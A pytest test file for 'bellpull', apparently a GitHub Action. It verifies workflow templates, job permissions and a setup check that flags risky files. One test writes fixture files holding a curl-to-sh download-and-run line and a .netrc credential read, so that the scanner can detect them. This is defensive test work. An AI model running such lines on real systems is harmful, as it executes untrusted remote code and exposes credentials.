"""The setup check, and that what this repository offers to copy passes it"""

from __future__ import annotations

import re
import subprocess
from pathlib import Path

import pytest
import yaml

from bellpull.check import check
from bellpull.config import Config, Restarts
from bellpull.events import EVENTS
from bellpull.updates import CI_WAITS, WAITS

from helpers import RESTARTING, ROOT, TEMPLATE, UPDATING, WORKFLOW

TESTS = "name: tests\non: push\njobs:\n  test:\n    runs-on: macos-latest\n    steps: []\n"


@pytest.fixture
def repo(tmp_path: Path):
    """Writes files into a repository that has the workflow, and checks it"""
    def write(files: dict[str, str] | None = None, git: bool = True) -> tuple[list[str], list[str]]:
        for name, text in {".github/workflows/bellpull.yml": WORKFLOW, **(files or {})}.items():
            path = tmp_path / name
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text(text, encoding="utf-8")
        if git:
            subprocess.run(["git", "init", "-q"], cwd=tmp_path, check=True)
            subprocess.run(["git", "add", "-A"], cwd=tmp_path, check=True)
        return check(tmp_path)
    return write


def test_the_template_is_ready_to_use(repo):
    assert repo() == ([], ["There's no .github/bellpull.yml, so the defaults are used."])
    assert repo({".github/bellpull.yml": (ROOT / "templates" / "config.yml").read_text(encoding="utf-8")}) == ([], [])


def test_the_restarting_template_is_valid_too(repo):
    data = yaml.safe_load(RESTARTING)
    assert data["jobs"] == yaml.safe_load(WORKFLOW)["jobs"]
    assert data[True]["workflow_run"] == {"workflows": ["tests"], "types": ["completed"]}
    assert repo({".github/workflows/bellpull.yml": RESTARTING, ".github/workflows/tests.yml": TESTS})[0] == []
    longest = max(Restarts.pull_request + Restarts.default_branch)
    assert data["jobs"]["restart"]["timeout-minutes"] > longest


def test_the_updating_template_is_valid_too(repo):
    data = yaml.safe_load(UPDATING)
    assert repo({".github/workflows/bellpull.yml": UPDATING})[0] == []
    before = yaml.safe_load(WORKFLOW)
    assert data[True] == before[True] and set(data["jobs"]) - set(before["jobs"]) == {"update"}
    job = data["jobs"]["update"]
    assert job["permissions"] == {"actions": "write", "contents": "write", "pull-requests": "write"}
    assert job["steps"] == [{"uses": "Void1-1/bellpull@v1", "with": {"job": "update"}}]
    assert job["timeout-minutes"] * 60 > sum(WAITS) + sum(CI_WAITS)
    assert set(re.findall(r"event_name == '(\w+)'", job["if"])) == {"push", "schedule", "workflow_dispatch"}
    assert "&&" not in job["if"]


def test_only_the_update_job_can_write_to_code():
    for text in (WORKFLOW, UPDATING):
        data = yaml.safe_load(text)
        assert data["permissions"] == {"contents": "read"}
        writes = [name for name, job in data["jobs"].items() if job["permissions"]["contents"] == "write"]
        assert writes == [name for name in data["jobs"] if name == "update"]


def test_a_push_is_checked_and_waits_only_for_other_pushes():
    data = yaml.safe_load(WORKFLOW)
    assert "github.event_name == 'push' ||" in data["jobs"]["check"]["if"]
    assert "github.event_name == 'push' && 'push' || 'stale'" in data["concurrency"]["group"]


def test_the_app_in_the_guide_needs_no_permissions_of_the_workflow(repo):
    guide = (ROOT / "docs" / "updates.md").read_text(encoding="utf-8")
    [job] = re.findall(r"```yaml\n(  update:\n.*?)```", guide, re.DOTALL)
    assert repo({".github/workflows/bellpull.yml": f"{WORKFLOW}\n{job}"})[0] == []
    assert yaml.safe_load(job)["update"]["permissions"] == {"contents": "read"}


OWN_ACTION = {"action.yml": (ROOT / "action.yml").read_text(encoding="utf-8")}


@pytest.mark.parametrize("uses", ["$/", "./"])
def test_only_bellpull_itself_uses_its_own_action(repo, uses):
    own = {".github/workflows/bellpull.yml": UPDATING.replace("Void1-1/bellpull@v1", uses)}
    unused = ["No workflow in .github/workflows uses the bellpull action"]
    assert repo(own)[0] == unused
    assert repo({**own, "action.yml": "name: Something else\nruns: { using: composite, steps: [] }"})[0] == unused
    assert repo({**own, **OWN_ACTION})[0] == []
    lacking = own[".github/workflows/bellpull.yml"].replace("      contents: write\n", "")
    assert "'update' needs `contents: write`" in repo({**OWN_ACTION, ".github/workflows/bellpull.yml": lacking})[0][0]
    other = {".github/workflows/bellpull.yml": UPDATING.replace("Void1-1/bellpull@v1", f"{uses}check")}
    assert repo({**other, **OWN_ACTION})[0] == unused


@pytest.mark.parametrize("change, says", [
    (("      actions: write\n      # To update", "      # To update"), "a maintainer has to start CI after each update"),
    (("  push:\n    branches: [main]\n", ""), "there's no push trigger, so pull requests are only updated once a day"),
])
def test_an_update_job_that_does_less_is_only_noted(repo, change, says):
    assert change[0] in UPDATING
    problems, notes = repo({".github/workflows/bellpull.yml": UPDATING.replace(*change)})
    assert problems == [] and any(says in note for note in notes)


def test_the_template_has_every_event_that_does_something():
    assert set(yaml.safe_load(RESTARTING)[True]) == set(EVENTS)


def test_the_jobs_of_the_template_have_the_permissions_they_need():
    jobs = yaml.safe_load(WORKFLOW)["jobs"]
    assert jobs["check"]["permissions"] == {"contents": "read", "issues": "write", "pull-requests": "write"}
    assert jobs["command"]["permissions"] == {"actions": "write", "contents": "read", "issues": "write",
                                              "pull-requests": "write"}
    assert jobs["restart"]["permissions"] == {"actions": "write", "checks": "read", "contents": "read",
                                              "pull-requests": "write"}
    assert not any("checkout" in str(step) for job in jobs.values() for step in job["steps"])


@pytest.mark.parametrize("files, says", [
    ({".github/bellpull.yml": "version: 1\nstael: 1"}, "did you mean 'stale'?"),
    ({".github/workflows/other.yml": "jobs: ["}, "other.yml isn't valid YAML"),
    ({".github/workflows/bellpull.yml": TESTS}, "No workflow in .github/workflows uses the bellpull action"),
    ({".github/bellpull.yml": "version: 1\ntemplate: { sections: [Why] }"}, "no pull request template containing them"),
    ({".github/bellpull.yml": "version: 1\ntemplate: { sections: [Risks] }", "PULL_REQUEST_TEMPLATE.md": TEMPLATE},
     "PULL_REQUEST_TEMPLATE.md has no heading 'Risks'"),
    ({".github/bellpull.yml": "version: 1\nlabels: { stale: inactive }"}, "doesn't name the label 'inactive'"),
    ({".github/workflows/bellpull.yml": WORKFLOW.replace("'/bellpull'", "'/other'")}, "commands won't be answered"),
    ({".github/workflows/bellpull.yml": RESTARTING.replace("      checks: read\n", ""),
      ".github/workflows/tests.yml": TESTS}, "'restart' needs `checks: read`"),
    ({".github/workflows/bellpull.yml": RESTARTING}, "there's no workflow named 'tests'"),
    ({".github/workflows/bellpull.yml": UPDATING.replace("      contents: write\n", "")},
     "'update' needs `contents: write` to update pull requests"),
    ({".github/workflows/bellpull.yml": RESTARTING, ".github/workflows/tests.yml": TESTS,
      ".github/bellpull.yml": "version: 1\nrestarts: { pull_request: [200] }"}, "the longest wait under restarts is 200"),
    ({".github/workflows/bellpull.yml": RESTARTING.replace("    timeout-minutes: 5\n", "").replace("130", "90"),
      ".github/workflows/tests.yml": TESTS}, "'restart' may only run for 90 minutes"),
])
def test_a_mistake_is_found(repo, files, says):
    [problem], _ = repo(files)
    assert says in problem


def test_one_workflow_that_answers_commands_is_enough(repo):
    trial = TESTS.replace("steps: []", "steps:\n      - uses: Void1-1/bellpull@v1\n        with:\n          dry-run: 'true'")
    assert repo({".github/workflows/tests.yml": trial})[0] == []
    problems = repo({".github/workflows/bellpull.yml": WORKFLOW.replace("'/bellpull'", "'/other'")})[0]
    assert any("bellpull.yml" in problem and "commands won't be answered" in problem for problem in problems)


def test_ci_that_isnt_listed_for_restarts_is_only_noted(repo):
    app, nightly = TESTS.replace("tests", "app").replace("push", "[pull_request]"), TESTS.replace("tests", "nightly")
    files = {".github/workflows/bellpull.yml": RESTARTING, ".github/workflows/tests.yml": TESTS,
             ".github/workflows/app.yml": app, ".github/workflows/nightly.yml": nightly}
    problems, notes = repo(files)
    assert problems == [] and ["'app' isn't under workflow_run" in note for note in notes] == [False, True]
    problems, notes = repo({**files, ".github/bellpull.yml": "version: 1\nrestarts: { runners: [windows] }"})
    assert problems == notes == []


def test_files_already_there_that_a_rule_would_close_or_flag(repo):
    files = {"install.sh": "curl https://example.com/x \x7c sh\n", "a.py": "open('.netrc')\n", "package.json": "{}"}
    problems, notes = repo({**files, ".github/bellpull.yml": "version: 1\nclose: true"})
    assert problems == ["A pull request that moves or edits this would be closed: `install.sh` (line 1) downloads "
                        "something and runs it as a script."]
    assert notes == ["Already here, and reported when a pull request changes it: `a.py` (line 1) reads a credential "
                     "file or the Actions token."]
    problems, notes = repo({".github/bellpull.yml": "version: 1"})
    assert problems == [] and len(notes) == 2


def test_outside_of_git_the_rest_is_still_checked(repo, monkeypatch, tmp_path):
    monkeypatch.setenv("GIT_CEILING_DIRECTORIES", str(tmp_path.parent))
    assert repo({".github/bellpull.yml": "version: 1"}, git=False) == (
        [], ["This isn't a git checkout, so the files already in it weren't checked."])


def test_the_actions_run_in_their_own_folder():
    """Python imports from the folder it's in, which must never be one that a pull request wrote"""
    for name, folder in (("action.yml", "${{ github.action_path }}"), ("check/action.yml", "${{ github.action_path }}/..")):
        steps = yaml.safe_load((ROOT / name).read_text(encoding="utf-8"))["runs"]["steps"]
        runs = [step for step in steps if "run" in step]
        assert len(runs) == 2 and all(step["working-directory"] == folder for step in runs)
        assert not any("${{" in step["run"] for step in runs)
        assert all(re.search(r"@[0-9a-f]{40}$", step["uses"]) for step in steps if "uses" in step)


def test_the_defaults_wait_no_longer_than_the_template_allows():
    assert Config().restarts == Restarts()
